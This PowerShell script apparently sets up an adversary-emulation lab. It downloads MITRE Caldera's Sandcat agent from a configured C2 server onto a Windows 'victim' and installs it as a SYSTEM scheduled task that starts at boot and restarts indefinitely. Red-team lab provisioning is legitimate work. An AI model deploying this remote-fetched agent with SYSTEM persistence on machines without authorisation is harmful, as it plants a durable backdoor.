<#
.SYNOPSIS
  Run a Caldera Sandcat agent on the Windows victim as a SYSTEM scheduled task (idempotent).
.NOTES
  Env: OLYMPUS_CALDERA_URL
#>
[CmdletBinding()]
param()
$ErrorActionPreference = 'Stop'
$ProgressPreference = 'SilentlyContinue'
function Write-Step([string]$Message) { Write-Output "[olympus:caldera_agent] $Message" }

$server = $env:OLYMPUS_CALDERA_URL
if (-not $server) { throw 'OLYMPUS_CALDERA_URL is not set' }
$exe = 'C:\Users\Public\sandcat.exe'
$task = 'OlympusSandcat'

if (-not (Test-Path $exe)) {
  Write-Step "Downloading Sandcat from $server"
  $headers = @{ file = 'sandcat.go'; platform = 'windows' }
  for ($i = 0; $i -lt 30 -and -not (Test-Path $exe); $i++) {
    try { Invoke-WebRequest -UseBasicParsing -Method Post -Uri "$server/file/download" -Headers $headers -OutFile $exe -TimeoutSec 20 }
    catch { Start-Sleep -Seconds 10 }
  }
  if (-not (Test-Path $exe)) { throw "Caldera at $server never served Sandcat" }
}

if (-not (Get-ScheduledTask -TaskName $task -ErrorAction SilentlyContinue)) {
  Write-Step 'Registering scheduled task'
  $action = New-ScheduledTaskAction -Execute $exe -Argument "-server $server -group red"
  $trigger = New-ScheduledTaskTrigger -AtStartup
  $settings = New-ScheduledTaskSettingsSet -RestartCount 999 -RestartInterval (New-TimeSpan -Minutes 1) -ExecutionTimeLimit 0
  Register-ScheduledTask -TaskName $task -Action $action -Trigger $trigger -Settings $settings -User 'SYSTEM' -RunLevel Highest | Out-Null
}
Start-ScheduledTask -TaskName $task
Write-Step 'done'
